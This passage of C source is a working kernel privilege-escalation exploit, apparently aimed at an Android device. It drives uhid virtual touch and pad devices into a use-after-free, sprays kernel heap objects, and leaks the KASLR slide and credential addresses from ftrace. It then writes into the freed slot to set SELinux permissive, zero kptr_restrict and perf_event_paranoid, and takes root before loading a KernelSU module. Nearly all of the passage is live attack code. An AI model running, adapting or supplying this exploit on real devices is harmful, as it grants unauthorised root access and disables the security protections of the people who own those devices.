        if (strstr(phys, needle)) {
            snprintf(out, cap, "%s", path);
            close(fd);
            return 0;
        }
        close(fd);
    }
    return -1;
}

static int learn_value(int touchfd, int padfd, const char *needle,
                          const unsigned char *rep, size_t n)
{
    char path[64] = "";
    struct input_event ev;
    int fd, val = -1;
    long deadline;

    for (int t = 0; t < 30 && !path[0]; t++) {
        if (find_touch_event(path, sizeof(path), needle) != 0)
            usleep(50000);
    }
    if (!path[0])
        return -1;
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (read(fd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
        ;
    /* Prime: the touch's own MUTE report toggles is_touch_on (1 -> 0)
     * and the touch dev's switch state (0 -> 1), so the following pad
     * report (value 0) is a real state change and produces an event. */
    {
        unsigned char tr[6] = { 0x01, 0x00, 0x00, 0x00, 0x00, 0x04 };

        uhid_input_raw(touchfd, tr, sizeof(tr));
        usleep(50000);
        while (read(fd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
            ;
    }
    uhid_input_raw(padfd, rep, n);
    deadline = now_ms() + 500;
    while (now_ms() < deadline && val < 0) {
        ssize_t r = read(fd, &ev, sizeof(ev));

        if (r != (ssize_t)sizeof(ev)) {
            usleep(5000);
            continue;
        }
        if (ev.type == EV_SW && ev.code == SW_MUTE_DEVICE)
            val = ev.value;
    }
    close(fd);
    return val;
}

/* ---- victim -------------------------------------------------------- */

static char proc_state(pid_t p)
{
    char path[64], buf[256], *rp;
    int fd, n;

    snprintf(path, sizeof(path), "/proc/%d/stat", (int)p);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return '?';
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return '?';
    buf[n] = 0;
    rp = strrchr(buf, ')');
    if (!rp || rp[1] != ' ')
        return '?';
    return rp[2];
}

static int proc_wchan_has(pid_t p, const char *needle)
{
    char path[64], buf[128];
    int fd, n;

    snprintf(path, sizeof(path), "/proc/%d/wchan", (int)p);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    n = (int)read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    return strstr(buf, needle) != NULL;
}

struct cap_hdr {
    uint32_t version;
    int pid;
};
struct cap_data {
    uint32_t effective, permitted, inheritable;
};

static void cap_raise(void)
{
    struct cap_hdr h = { 0x20080522u, 0 };
    struct cap_data d[2];

    if (syscall(SYS_capget, &h, d) == 0) {
        d[0].effective = d[0].permitted;
        d[1].effective = d[1].permitted;
        syscall(SYS_capset, &h, d);
    }
}

/* S25-style raw scan: no ring-page parsing, just pattern-match the event
 * payload at 4-byte granularity (pid, call_site, ptr, bytes_req,
 * bytes_alloc).  The last match is bprm->cred. */
static int spray_verify(unsigned char *buf, unsigned long long target,
                        int fixed, int value)
{
    static unsigned char *rawv;
    int hits;

    if (!rawv)
        rawv = malloc(BUF_BYTES);
    for (int retry = 0; retry < 6; retry++) {
        hits = 0;
        spray_drain();
        trace_clear();
        wr(TR "/tracing_on", "1");
        if (fixed)
            build_fixed(buf, target, value);
        else
            build_zero(buf, target, value);
        spray_spread(2048, 40, buf);
        wr(TR "/tracing_on", "0");
        if (rawv) {
            for (int cpu_i = 0; cpu_i < g_nonline; cpu_i++) {
                int cpu = g_oncpu[cpu_i];
                long n = read_cpu(cpu, rawv, BUF_BYTES);

                if (n <= 0)
                    continue;
                for (size_t i = 32; i + 32 <= (size_t)n; i += 4) {
                    for (int ci = 0; ci < g_ftN; ci++) {
                        if (u64(rawv, i) == g_ftCand[ci])
                            hits++;
                    }
                }
            }
        }
        if (hits > 0)
            return hits;
        usleep(20000);
    }
    return 0;
}

/* Trigger a store and prove the pad used *our* fresh fake: the input core
 * increments the fake's num_vals (0x5e0) before storing the event.  The
 * message holding that buffer comes back through recv() with num_vals=1.
 * Retry with a fresh spray until the proof shows up. */
static int store_verified(int padfd, unsigned char *buf,
                          unsigned long long target, int fixed, int value)
{
    static unsigned char msg[SPRAY_LEN];
    long uvms = getenv("UVMS") ? atol(getenv("UVMS")) : 300000;

    for (int retry = 0; retry < 8; retry++) {
        int found = 0;

        spray_drain();
        if (fixed)
            build_fixed(buf, target, value);
        else
            build_zero(buf, target, value);
        spray_spread(2048, 40, buf);
        uhid_input_raw(padfd, (const unsigned char *)"\x02\x02", 2);
        usleep(uvms);
        for (int p = 0; p < SPRAY_PAIRS; p++) {
            for (;;) {
                ssize_t n = recv(spray_fd[p][1], msg, SPRAY_LEN,
                                 MSG_DONTWAIT);

                if (n != (ssize_t)SPRAY_LEN)
                    break;
                if (u32(msg, DEV_NUM) == 1)
                    found++;
            }
        }
        if (found)
            return found;
        usleep(30000);
    }
    return 0;
}

struct pp_ctx {
    unsigned long long addr;
    int hits;
};

static void pp_cb(const unsigned char *p, size_t total, void *ctx)
{
    struct pp_ctx *c = ctx;

    (void)total;
    if (u64(p, 16) != c->addr)
        return;
    printf("[pp] parsed rec pid=%u site=%#llx ptr=%#llx", u32(p, 4),
           u64(p, 8), u64(p, 16));
    puts("");
    c->hits++;
}

static void dv_cb(const unsigned char *p, size_t total, void *ctx)
{
    int pid = *(int *)ctx;

    (void)total;
    if ((int)u32(p, 4) != pid)
        return;
    printf("[dv] rec site=%#llx ptr=%#llx req=%llu alloc=%llu",
           u64(p, 8), u64(p, 16), u64(p, 24), u64(p, 32));
    puts("");
}

static unsigned long long find_cred_scan(int pid, unsigned long long slide)
{
    unsigned char *raw = malloc(BUF_BYTES);
    unsigned long long site = SITE_CRED + slide, cred = 0;
    int hits = 0;

    if (!raw)
        return 0;
    for (int cpu_i = 0; cpu_i < g_nonline; cpu_i++) {
        int cpu = g_oncpu[cpu_i];
        long n = read_cpu(cpu, raw, BUF_BYTES);

        if (n <= 0)
            continue;
        /* Only scan committed bytes of each ring page: bytes beyond
         * commit are stale leftovers from an earlier lap and can repeat
         * an old record (same pid after reuse is rare, but the pattern
         * scan must not trust them). */
        for (long base = 0; base + (long)PAGE <= n; base += PAGE) {
            unsigned long long commit = u64(raw, base + 8);
            size_t o = (size_t)base + 16;
            size_t end = (size_t)base + 16 + commit;

            if (end > (size_t)base + PAGE)
                end = (size_t)base + PAGE;
            for (size_t i = o + 8; i + 32 <= end; i += 4) {
                if (pid >= 0 && u32(raw, i - 4) != (unsigned)pid)
                    continue;
                if (u64(raw, i + 16) == 216ULL) {
                    printf("[cd216] pid=%u site=%#llx req=%llu alloc=%llu ptr=%#llx",
                           u32(raw, i - 4), u64(raw, i), u64(raw, i + 16),
                           u64(raw, i + 24), u64(raw, i + 8));
                    puts("");
                    continue;
                }
                if (u64(raw, i) != site)
                    continue;
                if (u64(raw, i + 16) != 0xb8ULL ||
                    u64(raw, i + 24) != 0xc0ULL)
                    continue;
                if ((u64(raw, i + 8) >> 48) != 0xffffULL)
                    continue;
                printf("[cs] hit cpu=%d pid=%u off=%zu site=%#llx req=%llu alloc=%llu ptr=%#llx",
                       cpu, u32(raw, i - 4), i - (size_t)base, u64(raw, i),
                       u64(raw, i + 16), u64(raw, i + 24), u64(raw, i + 8));
                puts("");
                cred = u64(raw, i + 8);
                hits++;
            }
        }
    }
    printf("[ch] cred scan hits=%d cred=%#llx\n", hits, cred);
    free(raw);
    return cred;
}

/* signal_struct of a freshly forked child: copy_signal's
 * kmem_cache_alloc(signal_cachep) record carries the parent's pid and
 * bytes_req=sizeof(struct signal_struct)=1120.  kcmp takes the higher
 * exec_update_lock first, so the victim's signal_struct must sit above
 * the parker's; the trace lets us pick such a victim instead of betting. */
struct sig_ctx {
    int pid;
    unsigned long long last;
    int hits;
};

static void sig_cb(const unsigned char *p, size_t total, void *ctx)
{
    struct sig_ctx *c = ctx;

    (void)total;
    if (u32(p, 4) != (unsigned)c->pid)
        return;
    if (u64(p, 24) != 1120ULL)
        return;
    if ((u64(p, 16) >> 48) != 0xffffULL)
        return;
    c->last = u64(p, 16);
    c->hits++;
}

static unsigned long long scan_sig(int pid)
{
    static unsigned char *raw;
    struct sig_ctx c = { pid, 0, 0 };

    if (!raw)
        raw = malloc(BUF_BYTES);
    if (!raw)
        return 0;
    for (int cpu_i = 0; cpu_i < g_nonline; cpu_i++) {
        int cpu = g_oncpu[cpu_i];
        long n = read_cpu(cpu, raw, BUF_BYTES);

        if (n > 0)
            trace_scan(raw, n, sig_cb, &c);
    }
    if (c.hits != 1)
        printf("[sg] pid=%d hits=%d sig=%#llx\n", pid, c.hits, c.last);
    return c.last;
}

/* kptr_restrict=0 makes the text trace print real pointers; the victim's
 * prepare_creds allocation is then readable straight from /trace. */
static unsigned long long find_cred_text(pid_t victim)
{
    FILE *f;
    char line[1024], tag[32];
    unsigned long long cred = 0;
    int hits = 0;

    snprintf(tag, sizeof(tag), "-%d", (int)victim);
    f = fopen(TR "/trace", "r");
    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        char *p;

        if (!strstr(line, "prepare_creds+0x2c"))
            continue;
        if (!strstr(line, "bytes_req=184"))
            continue;
        if (!strstr(line, tag))
            continue;
        p = strstr(line, "ptr=");
        if (!p)
            continue;
        p += 4;
        if (strlen(p) >= 16) {
            cred = strtoull(p, NULL, 16);
            hits++;
        }
    }
    fclose(f);
    printf("[ch] cred text hits=%d cred=%#llx\n", hits, cred);
    return cred;
}

int ksu_materialize(void);
int ksu_finish(void);
int ksu_load_module_child(void);
extern unsigned long long g_slide;

static void capcheck(void)
{
    FILE *f;
    int sr = -99, sg = -99;
    int sr_errno = 0, sg_errno = 0;

    cap_raise();
    if (geteuid() != 0 || getuid() != 0) {
        /* With patched effective caps (including CAP_SETUID) this is enough
         * to become root uid; avoids brittle cred uid-field overwrites. */
        errno = 0;
        sg = setresgid(0, 0, 0);
        sg_errno = errno;
        errno = 0;
        sr = setresuid(0, 0, 0);
        sr_errno = errno;
        if (sr != 0) {
            /* fallback attempts */
            errno = 0;
            sr = setreuid(0, 0);
            sr_errno = errno;
        }
        if (geteuid() != 0) {
            errno = 0;
            sr = (int)syscall(SYS_setuid, 0);
            sr_errno = errno;
        }
        if (getegid() != 0) {
            errno = 0;
            sg = setregid(0, 0);
            sg_errno = errno;
        }
        printf("[capcheck] setresuid rc=%d errno=%d setresgid rc=%d errno=%d now uid=%d euid=%d gid=%d egid=%d\n",
               sr, sr_errno, sg, sg_errno, (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
    }
    {
        FILE *sf = fopen("/proc/self/status", "r");
        char sl[256];

        if (sf) {
            while (fgets(sl, sizeof(sl), sf)) {
                if (!strncmp(sl, "Uid:", 4) || !strncmp(sl, "Gid:", 4) ||
                    !strncmp(sl, "Cap", 3))
                    printf("[capcheck] %s", sl);
            }
            fclose(sf);
        }
    }
    f = fopen("/proc/self/status", "r");
    char line[256];
    char eff[64] = "?", bnd[64] = "?", uid[32] = "?";
    char out[256];

    if (f) {
        while (fgets(line, sizeof(line), f)) {
            if (!strncmp(line, "CapEff:", 7))
                sscanf(line + 7, "%63s", eff);
            else if (!strncmp(line, "CapBnd:", 7))
                sscanf(line + 7, "%63s", bnd);
            else if (!strncmp(line, "Uid:", 4))
                sscanf(line + 4, "%31s", uid);
        }
        fclose(f);
    }
    snprintf(out, sizeof(out), "CAP uid=%s eff=%s bnd=%s\n", uid, eff, bnd);
    (void)!write(3, out, strlen(out));
    printf("[capcheck] %s", out);
    if (getenv("CHILD_KSU")) {
        int lr = ksu_load_module_child();

        printf("[capcheck] module load rc=%d\n", lr);
    }
    _exit(0);
}

/* ---- main ---------------------------------------------------------- */

/* KASLR slide leaked from the input_dev allocation trace; the KernelSU
 * module patcher needs it to turn the ko-syms link-time VAs into runtime
 * addresses for this boot. */
unsigned long long g_slide;

/* Pad first, touch second, so the touch input_dev is the newest
 * kmalloc-2k on this CPU. The caller destroys the touch immediately. */
static int fresh_pair(int *pad, int *touch, int round)
{
    char pn[16], tn[16], pp[24], tp[24];
    int np = -1, nt = -1, pad_ok = 0, touch_ok = 0;

    snprintf(pn, sizeof(pn), "ch-padL%d", round);
    snprintf(tn, sizeof(tn), "ch-touchL%d", round);
    snprintf(pp, sizeof(pp), "pL%d/pad", round);
    snprintf(tp, sizeof(tp), "pL%d/touch", round);
    np = uhid_open();
    nt = uhid_open();
    if (np < 0 || nt < 0)
        goto fail;
    if (uhid_create(np, pn, pp, 0x1102, rdesc_pad, sizeof(rdesc_pad)) != 0 ||
        !pump_until_start(np, now_ms() + 2000))
        goto fail;
    pad_ok = 1;
    /* Keep the trace window to this touch alloc, its free, and the key spray. */
    if (!key_warned) {
        trace_clear();
        wr(TR "/tracing_on", "1");
    }
    if (uhid_create(nt, tn, tp, 0x1101, rdesc_touch, sizeof(rdesc_touch)) != 0 ||
        !pump_until_start(nt, now_ms() + 2000))
        goto fail;
    touch_ok = 1;
    *pad = np;
    *touch = nt;
    return 0;
fail:
    if (touch_ok)
        uhid_destroy(nt);
    if (pad_ok)
        uhid_destroy(np);
    if (nt >= 0)
        close(nt);
    if (np >= 0)
        close(np);
    return -1;
}

static int exploit_main(int argc, char **argv)
{
    unsigned char *buf;
    unsigned char rep[2] = { 0x02, 0x02 };
    int slide_ok = 0;
    unsigned long long slide = 0, ctl, cred = 0;
    int ft = -1, fp = -1, ft1 = -1, fp1 = -1, ft2 = -1, fp2 = -1, value = -1;
    pid_t victim = -1;
    int gp[2] = { -1, -1 }, rp[2] = { -1, -1 };
    int done = 0;
    cpu_set_t reclaim_saved;
    int reclaim_pinned = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    setenv("ROOTW", "1", 1);
    /* Default: cap-only (known-good on this device). The child uses
     * CAP_SETUID to setresuid(0,0,0) before GRANT_ROOT/module load.
     * Set CAPONLY=0 to attempt cred uid/gid zeroing via the primitive. */
    if (!getenv("CAPONLY")) setenv("CAPONLY", "1", 0);
    setenv("SELINUX", "1", 1);
    setenv("CHILD_KSU", "1", 1);
    setenv("UVMS", "40000", 1);
    setenv("HOLDN", "128", 1);
    if (argc > 1 && !strcmp(argv[1], "capcheck")) {
        capcheck();
        return 0;
    }
    if (spray_setup() != 0)
        return 1;
    cpus_ensure();
    if (g_nonline > 8 && nl_setup() != 0)
        printf("[ch] netlink spray unavailable errno=%d\n", errno);
    else if (g_nonline > 8)
        printf("[ch] netlink spray ready fds=%d rcvbuf=%d\n",
               NL_SPRAY_FDS, nl_rcvbuf);
    buf = malloc(SPRAY_LEN);
    if (!buf)
        return 1;

    for (int attempt = 0; attempt < 4 && !slide_ok; attempt++) {
        if (attempt)
            printf("[ch] slide leak retry %d\n", attempt);
        slide = leak_slide(&slide_ok);
    }
    if (!slide_ok) {
        puts("[ch] slide leak failed");
        return 1;
    }
    g_slide = slide;
    ctl = SITE_PARANOID + slide;
    printf("[ch] ctl=%#llx paranoid before=%d\n", ctl,
           read_int_file("/proc/sys/kernel/perf_event_paranoid"));

    /* three pairs: pair0 = control + perm-low retarget, pair1 = perm-high,
     * pair2 = bset.  A pair's first in-window store is the reliable case. */
    ft = uhid_open();
    fp = uhid_open();
    ft1 = uhid_open();
    fp1 = uhid_open();
    ft2 = uhid_open();
    fp2 = uhid_open();
    if (ft < 0 || fp < 0 || ft1 < 0 || fp1 < 0 || ft2 < 0 || fp2 < 0)
        return 1;
    printf("[ch] cpus allowed=%d\n", g_nonline);
    if (pin_reclaim(&reclaim_saved) == 0) {
        reclaim_pinned = 1;
        printf("[ch] reclaim pinned to cpu %d before alloc\n", g_reclaim_cpu);
    }
    trace_clear();
    wr(TR "/tracing_on", "1");
    uhid_create(ft, "ch-touch0", "p1/touch", 0x1101, rdesc_touch,
                sizeof(rdesc_touch));
    pump_until_start(ft, now_ms() + 2000);
    {
        unsigned char *raw3;

        wr(TR "/tracing_on", "0");
        usleep(100000);
        raw3 = malloc(BUF_BYTES);
        if (raw3) {
            for (int cpu3_i = 0; cpu3_i < g_nonline; cpu3_i++) {
                int cpu3 = g_oncpu[cpu3_i];
                long n3 = read_cpu(cpu3, raw3, BUF_BYTES);

                if (n3 <= 0)
                    continue;
                for (size_t i3 = 32; i3 + 32 <= (size_t)n3; i3 += 4) {
                    if (u64(raw3, i3 + 16) == 1592ULL &&
                        u64(raw3, i3 + 24) == 2048ULL &&
                        (u64(raw3, i3 + 8) >> 48) == 0xffffULL) {
                        g_ftA = u64(raw3, i3 + 8);
                        g_ftCand[g_ftN < 4 ? g_ftN : 3] = g_ftA; if (g_ftN < 4) g_ftN++; printf("[sw] input_dev cand=%#llx", g_ftA); puts("");
                    }
                }
            }
            free(raw3);
        }
        printf("[sw] touch A=%#llx\n", g_ftA);
    }
    uhid_create(fp, "ch-pad0", "p1/pad", 0x1102, rdesc_pad,
                sizeof(rdesc_pad));
    pump_until_start(fp, now_ms() + 2000);
    uhid_create(ft1, "ch-touch1", "p2/touch", 0x1101, rdesc_touch,
                sizeof(rdesc_touch));
    pump_until_start(ft1, now_ms() + 2000);
    uhid_create(fp1, "ch-pad1", "p2/pad", 0x1102, rdesc_pad,
                sizeof(rdesc_pad));
    pump_until_start(fp1, now_ms() + 2000);
    uhid_create(ft2, "ch-touch2", "p3/touch", 0x1101, rdesc_touch,
                sizeof(rdesc_touch));
    pump_until_start(ft2, now_ms() + 2000);
    uhid_create(fp2, "ch-pad2", "p3/pad", 0x1102, rdesc_pad,
                sizeof(rdesc_pad));
    pump_until_start(fp2, now_ms() + 2000);
    value = learn_value(ft, fp, "p1/touch", rep, sizeof(rep));
    printf("[ch] learn1=%d", learn_value(ft1, fp1, "p2/touch", rep, sizeof(rep)));
    puts("");
    printf("[ch] learn2=%d", learn_value(ft2, fp2, "p3/touch", rep, sizeof(rep)));
    puts("");
    printf("[ch] switch value=%d", value);
    puts("");
    for (int attempt = 1; attempt < 4 && value < 0; attempt++) {
        printf("[ch] learn retry %d\n", attempt);
        usleep(20000);
        value = learn_value(ft, fp, "p1/touch", rep, sizeof(rep));
        printf("[ch] switch value=%d", value);
        puts("");
    }
    if (value < 0) {
        puts("[ch] learn failed");
        return 1;
    }

    /* Pre-window: destroy the touch and prime the slot with a control
     * store.  The fake is primed so the following pad report lands in the
     * freed input_dev slot; SELinux and kptr_restrict are cleared next.
     * More than 8 cpus: allocate a new touch last and free it immediately
     * so the next GFP_KERNEL kmalloc (add_key) is the one that reclaims it.
     * The 8-core path still destroys the original touch and uses unix only. */
    printf("[ch] pre-window: destroy + control store\n");
    if (g_nonline <= 8) {
        uhid_destroy(ft);
        close(ft);
        ft = -1;
        {
            int hit = 0;

            for (int r = 0; r < 8 && !hit; r++) {
                spray_drain();
                build_zero(buf, ctl, value);
                spray_spread(2048, 40, buf);
                uhid_input_raw(fp, rep, sizeof(rep));
                usleep(30000);
                if (read_int_file("/proc/sys/kernel/perf_event_paranoid") == 0)
                    hit = 1;
                printf("[ch] pre ctl round %d -> %d\n", r,
                       read_int_file("/proc/sys/kernel/perf_event_paranoid"));
            }
            if (!hit) {
                puts("[ch] pre control store failed");
                return 1;
            }
        }
    } else {
        int hit = 0;

        key_prepare();
        trace_clear();
        wr(TR "/tracing_on", "1");
        for (int r = 0; r < 8 && !hit; r++) {
            int pad = fp, touch = -1;

            if (fresh_pair(&pad, &touch, r) != 0) {
                printf("[ch] fresh pair failed errno=%d\n", errno);
                pad = fp;
                if (ft >= 0) {
                    touch = ft;
                    ft = -1;
                }
            }
            spray_drain();
            build_zero(buf, ctl, value);
            if (touch >= 0) {
                uhid_destroy(touch);
                /* Next kmalloc-2k must be the sacrificial add_key. */
                key_capture(buf);
                close(touch);
            }
            spray_spread(2048, 40, buf);
            uhid_input_raw(pad, rep, sizeof(rep));
            usleep(30000);
            if (read_int_file("/proc/sys/kernel/perf_event_paranoid") == 0)
                hit = 1;
            printf("[ch] pre ctl round %d -> %d\n", r,
                   read_int_file("/proc/sys/kernel/perf_event_paranoid"));
            if (r == 0) {
                struct reclaim_probe rp;
                unsigned char *rawk = malloc(BUF_BYTES);
                int cpu = g_reclaim_cpu >= 0 ? g_reclaim_cpu : g_oncpu[0];

                wr(TR "/tracing_on", "0");
                memset(&rp, 0, sizeof(rp));
                if (rawk) {
                    long nk = read_cpu(cpu, rawk, BUF_BYTES);

                    if (nk > 0)
                        trace_scan_min(rawk, nk, 24, reclaim_probe_cb, &rp);
                    free(rawk);
                }
                printf("[ch] reclaim devs=%d kfree=%d reuse=%d req=%llu alloc=%llu ptr=%#llx site=%#llx recs=%d/%d\n",
                       rp.devs, rp.freed, rp.hit, rp.req, rp.alloc, rp.last,
                       rp.site, rp.kfree_recs, rp.kmalloc_recs);
            }
            if (hit) {
                fp = pad;
                key_hold = 1;
            } else if (pad != fp) {
                uhid_destroy(pad);
                close(pad);
            }
        }
        if (!hit) {
            puts("[ch] pre control store failed");
            return 1;
        }
    }
    /* 先置 SELinux permissive：Enforcing 下 shell 连 /proc/kallsyms
     * 都无法打开；这里用同一个 fake 的零写，窗口外完成。 */
    {
        int s_ok = 0;

        for (int round = 0; round < 4 && !s_ok; round++) {
            int fd;

            spray_drain();
            build_zero(buf, ADDR_SELINUX_STATE - 7 + slide, value);
            spray_spread(2048, 40, buf);
            uhid_input_raw(fp, rep, sizeof(rep));
            for (int a = 0; a < 10 && !s_ok; a++) {
                usleep(200000);
                fd = open("/proc/kallsyms", O_RDONLY | O_CLOEXEC);
                if (fd >= 0) {
                    close(fd);
                    s_ok = 1;
                }
            }
        }
        printf("[ch] selinux permissive=%d\n", s_ok);
        if (!s_ok)
            return 1;
    }
    spray_drain();
    build_zero(buf, ADDR_KPTR_RESTRICT + slide, value);
    spray_spread(2048, 40, buf);
    uhid_input_raw(fp, rep, sizeof(rep));
    usleep(40000);
    printf("[ch] kptr_restrict zero write issued");
    puts("");
    {
        int k_ok = 0;

        for (int round = 0; round < 3 && !k_ok; round++) {
            if (round) {
                spray_drain();
                build_zero(buf, ADDR_KPTR_RESTRICT + slide, value);
                spray_spread(2048, 40, buf);
                uhid_input_raw(fp, rep, sizeof(rep));
            }
            for (int a = 0; a < 13 && !k_ok; a++) {
                FILE *kf;
                char l[160];

                usleep(200000);
                kf = fopen("/proc/kallsyms", "r");
                if (kf) {
                    if (fgets(l, sizeof(l), kf)) {
                        printf("[ch] kallsyms: %.24s", l);
                        if (strtoull(l, NULL, 16) != 0)
                            k_ok = 1;
                    }
                    fclose(kf);
                }
            }
        }
        if (!k_ok) {
            puts("[-] kptr not zero");
            return 1;
        }
    }
    if (ksu_materialize() != 0) {
        printf("[-] ksu prep failed\n");
        return 1;
    }

    uhid_destroy(ft1);
    close(ft1);
    ft1 = -1;
    spray_drain();
    build_fixed(buf, SITE_PARANOID + 4 + slide, value);
    spray_spread(2048, 40, buf);
    uhid_input_raw(fp1, rep, sizeof(rep));
    usleep(120000);
    uhid_destroy(ft2);
    close(ft2);
    ft2 = -1;
    spray_drain();
    build_fixed(buf, SITE_PARANOID + 4 + slide, value);
    spray_spread(2048, 40, buf);
    uhid_input_raw(fp2, rep, sizeof(rep));
    usleep(120000);
    if (reclaim_pinned)
        unpin_reclaim(&reclaim_saved);

    for (int t = 0; t < 12 && !done; t++) {
        pid_t P;

        unsigned long long p_sig, v_sig = 0;

        int oldmode = getenv("OLDMODE") != NULL;

        if (!oldmode) {
            trace_clear();
            wr(TR "/tracing_on", "1");
        }
        P = hold_fork_parker();
        if (!oldmode)
            wr(TR "/tracing_on", "0");
        if (P <= 0)
            break;
        p_sig = oldmode ? 1 : scan_sig(getpid());
        hold_go_parker();
        if (hold_wait_parked(P, 20000) != 0 || !p_sig) {
            char pst='?'; char pw[96]="?"; {
                char path[64], buf[256]; int fd,n; char *rp;
                snprintf(path,sizeof path,"/proc/%d/stat",(int)P);
                fd=open(path,O_RDONLY|O_CLOEXEC); if(fd>=0){n=read(fd,buf,sizeof buf-1); close(fd); if(n>0){buf[n]=0; rp=strrchr(buf,')'); if(rp&&rp[1]==' ') pst=rp[2];}}
                snprintf(path,sizeof path,"/proc/%d/wchan",(int)P);
                fd=open(path,O_RDONLY|O_CLOEXEC); if(fd>=0){n=read(fd,pw,sizeof pw-1); close(fd); if(n>0){pw[n]=0;} else pw[0]=0;} else pw[0]=0;
            }
            printf("[ch] try %d: parker bad (parked/leak) p=%#llx P=%d st=%c wchan=%s wait=%s\n", t,
                   p_sig, (int)P, pst, pw, hold_last_wchan());
            hold_kill_parker();
            continue;
        }
        for (int k = 0; k < 8; k++) {
            if (pipe(gp) || pipe(rp)) {
                victim = -1;
                break;
            }
            if (!oldmode) {
                trace_clear();
                wr(TR "/tracing_on", "1");
            }
            victim = fork();
            if (victim == 0) {
                char ch;
                char *const av[] = { (char *)"chain_cred",
                                     (char *)"capcheck", NULL };

                dup2(rp[1], 3);
                dup2(gp[0], 4);
                for (int fd = 5; fd < 256; fd++)
                    close(fd);
                if (read(4, &ch, 1) != 1)
                    _exit(2);
                close(4);
                execve("/proc/self/exe", av, environ);
                _exit(3);
            }
            if (oldmode) {
                v_sig = 1;
                if (victim > 0)
                    break;
            }
            wr(TR "/tracing_on", "0");
            v_sig = scan_sig(getpid());
            if (victim > 0 && v_sig > p_sig)
                break;
            printf("[ch] try %d cand %d: v=%#llx p=%#llx -> refork\n",
                   t, k, v_sig, p_sig);
            if (victim > 0) {
                kill(victim, SIGKILL);
                waitpid(victim, NULL, WNOHANG);
            }
            close(gp[0]);
            close(rp[1]);
            gp[0] = gp[1] = rp[0] = rp[1] = -1;
            victim = -1;
        }
        if (victim <= 0) {
            hold_kill_parker();
            continue;
        }
        close(gp[0]);
        gp[0] = -1;
        close(rp[1]);
        rp[1] = -1;
        if (hold_install(victim, P) != 0) {
            printf("[ch] try %d: holder failed\n", t);
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            continue;
        }
        trace_clear();
        wr(TR "/tracing_on", "1");
        (void)!write(gp[1], "G", 1);
        {
            char vw[96] = "?";
            int vst = '?';
            int vblocked = 0;
            long deadline = now_ms() + 180;

            /* prepare_creds has already run once this wchan sticks. Stop
             * the ring then: the old blind 180 ms kept every kmalloc and
             * the credential record was the one that got overwritten. */
            while (now_ms() < deadline) {
                vst = proc_state(victim);
                proc_wchan_copy(victim, vw, sizeof(vw));
                vblocked = vst == 'D' &&
                    (proc_wchan_has(victim, "exec_mmap") ||
                     proc_wchan_has(victim, "exec_mm_release") ||
                     proc_wchan_has(victim, "begin_new_exec") ||
                     proc_wchan_has(victim, "rwsem") ||
                     proc_wchan_has(victim, "down_write") ||
                     proc_wchan_has(victim, "down_read") ||
                     proc_wchan_has(victim, "mmap") ||
                     proc_wchan_has(victim, "execve"));
                if (vblocked)
                    break;
                usleep(1000);
            }
            wr(TR "/tracing_on", "0");
            if (!vblocked) {
                printf("[ch] try %d: order wrong (state=%c wchan=%s)\n", t,
                       vst, vw);
                hold_release();
                kill(victim, SIGKILL);
                waitpid(victim, NULL, WNOHANG);
                hold_kill_parker();
                close(gp[1]);
                close(rp[0]);
                continue;
            }
        }
        if (getenv("TEXTDUMP")) {
            FILE *tf;
            char tl[1024];
            int shown = 0;
            unsigned long long rcred;

            if (getenv("KPTR")) {
                spray_drain();
                build_zero(buf, ADDR_KPTR_RESTRICT + slide, value);
                spray_spread(2048, 40, buf);
                uhid_input_raw(fp, rep, sizeof(rep));
                usleep(300000);
                printf("[tx] kptr zero issued");
                puts("");
            }
            wr(TR "/tracing_on", "0");
            rcred = find_cred_scan(victim, slide);
            printf("[tx] raw cred=%#llx", rcred);
            puts("");
            tf = fopen(TR "/trace", "r");
            if (tf) {
                while (fgets(tl, sizeof(tl), tf) && shown < 30) {
                    if (strstr(tl, "bytes_req=184") ||
                        strstr(tl, "bytes_req=1592") ||
                        strstr(tl, "prepare_creds") ||
                        strstr(tl, "prepare_ro_creds") ||
                        strstr(tl, "kdp_") || strstr(tl, "ro_cred")) {
                        printf("[tx] %s", tl);
                        shown++;
                    }
                }
                fclose(tf);
            }
            printf("[tx] done shown=%d\n", shown);
            hold_release();
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        {
            char cp[64], cb[64];
            int cf;

            snprintf(cp, sizeof(cp), "/proc/%d/comm", (int)victim);
            cf = open(cp, O_RDONLY);
            cb[0] = 0;
            if (cf >= 0) {
                int r = (int)read(cf, cb, sizeof(cb) - 1);
                close(cf);
                if (r > 0) {
                    cb[r] = 0;
                    if (cb[r - 1] == 10)
                        cb[r - 1] = 0;
                }
            }
            printf("[ch] try %d: victim frozen comm=%s", t, cb);
            puts("");
        }
        printf("[ch] victim=%d", (int)victim);
        puts("");

        if (getenv("WINDOWTEST")) {
            long t0 = now_ms();
            char last = '?';
            long lastt = 0;

            while (now_ms() - t0 < 5000) {
                char st = proc_state(victim);

                if (st != 'D' ||
                    !(proc_wchan_has(victim, "exec_mmap") ||
                      proc_wchan_has(victim, "exec_mm_release") ||
                      proc_wchan_has(victim, "rwsem") ||
                      proc_wchan_has(victim, "down_write"))) {
                    if (lastt == 0)
                        lastt = now_ms() - t0;
                }
                last = st;
                if (lastt && now_ms() - t0 > lastt + 50)
                    break;
                usleep(10000);
            }
            printf("[wt2] window_ms=%ld last_state=%c", lastt, last);
            puts("");
            hold_release();
            kill(victim, SIGKILL);
            waitpid(victim, NULL, WNOHANG);
            hold_kill_parker();
            close(gp[1]);
            close(rp[0]);
            return 0;
        }

        if (getenv("DUMPV")) {
            unsigned char *dv = malloc(BUF_BYTES);
            int dvid = (int)victim;

            wr(TR "/tracing_on", "0");
            if (dv) {
                for (int cpu2_i = 0; cpu2_i < g_nonline; cpu2_i++) {
